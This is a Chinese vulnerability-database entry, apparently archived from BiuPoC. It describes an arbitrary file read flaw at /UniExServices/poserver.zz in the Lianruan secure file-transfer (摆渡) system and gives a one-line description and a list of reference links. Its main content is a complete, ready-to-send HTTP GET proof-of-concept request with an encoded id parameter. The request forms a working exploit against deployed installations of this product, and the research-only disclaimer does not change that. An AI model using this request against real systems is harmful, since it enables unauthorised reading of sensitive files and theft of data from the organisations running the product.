---
title: 联软安全摆渡系统 /UniExServices/poserver.zz 路径存在任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: 联软安全摆渡系统
published: '2023-12-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e714a6f8-c127-45a0-9584-34dcb99b7497
biupoc_url: https://poc.biu.life/ti/lcVQwtWK6f23CPwbUrbuXM1VTh9uoalhXZNu07SYsSdLkoX5oTkr4UGtRjbHyU9bYl2DbniuW8hcIF4WWcj_8iflrZ5fSxo9WYB742ABHIhxf1o282khx3vvYp1OTq_xFxjp5Vtlp4U5RpAZB1-fPEjKQQ
references:
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cn-sec.com/archives/2738562.html
- https://cn-sec.com/archives/2741782.html
- https://github.com/Nriver/wy876-POC/blob/main/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_29325515/article/details/159028742
- https://cn-sec.com/archives/2753784.html
- https://cn-sec.com/archives/2742356.html
- https://blog.csdn.net/weixin_43567873/article/details/136449352
- https://deded.de/archives/a73aa83d-96da-41e6-a2f5-10f1f436aef9
---

# 联软安全摆渡系统 /UniExServices/poserver.zz 路径存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lcVQwtWK6f23CPwbUrbuXM1VTh9uoalhXZNu07SYsSdLkoX5oTkr4UGtRjbHyU9bYl2DbniuW8hcIF4WWcj_8iflrZ5fSxo9WYB742ABHIhxf1o282khx3vvYp1OTq_xFxjp5Vtlp4U5RpAZB1-fPEjKQQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：联软安全摆渡系统
- **收录日期**：2023-12-21
- **PoC 状态**：Public

## 描述

联软安全摆渡系统在/UniExServices/poserver.zz存在任意文件读取漏洞，攻击者成功利用该漏洞，可实现任意文件读取，获取敏感信息。

## PoC

```http
GET /UniExServices/poserver.zz?pgop=opendiskdoc&id=KmcgY3MtK3IpLSRfOXE9YmpkL2orbBdrKztnJCltInIrbDhyP24rOzhjPHI= HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip
Cache-Control: max-age=0
Connection: keep-alive
Sec-Ch-Ua: "Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"
Sec-Ch-Ua-Mobile: ?0
Sec-Ch-Ua-Platform: "Windows"
Upgrade-Insecure-Requests: 1
```

独立文件：[`pocs/2023/2023_联软安全摆渡系统-uniexservices-poserver-zz-路径存在任意文件读取漏洞.http`](../../pocs/2023/2023_联软安全摆渡系统-uniexservices-poserver-zz-路径存在任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/e714a6f8-c127-45a0-9584-34dcb99b7497
- https://github.com/Sec-Fork/POC-20241008/blob/main/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://github.com/adysec/POC/blob/main/wpoc/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://cn-sec.com/archives/2738562.html
- https://cn-sec.com/archives/2741782.html
- https://github.com/Nriver/wy876-POC/blob/main/%E8%81%94%E8%BD%AF/%E8%81%94%E8%BD%AF%E5%AE%89%E6%B8%A1UniNXG%E5%AE%89%E5%85%A8%E6%95%B0%E6%8D%AE%E4%BA%A4%E6%8D%A2%E7%B3%BB%E7%BB%9Fposerver.zz%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/weixin_29325515/article/details/159028742
- https://cn-sec.com/archives/2753784.html
- https://cn-sec.com/archives/2742356.html
- https://blog.csdn.net/weixin_43567873/article/details/136449352
- https://deded.de/archives/a73aa83d-96da-41e6-a2f5-10f1f436aef9
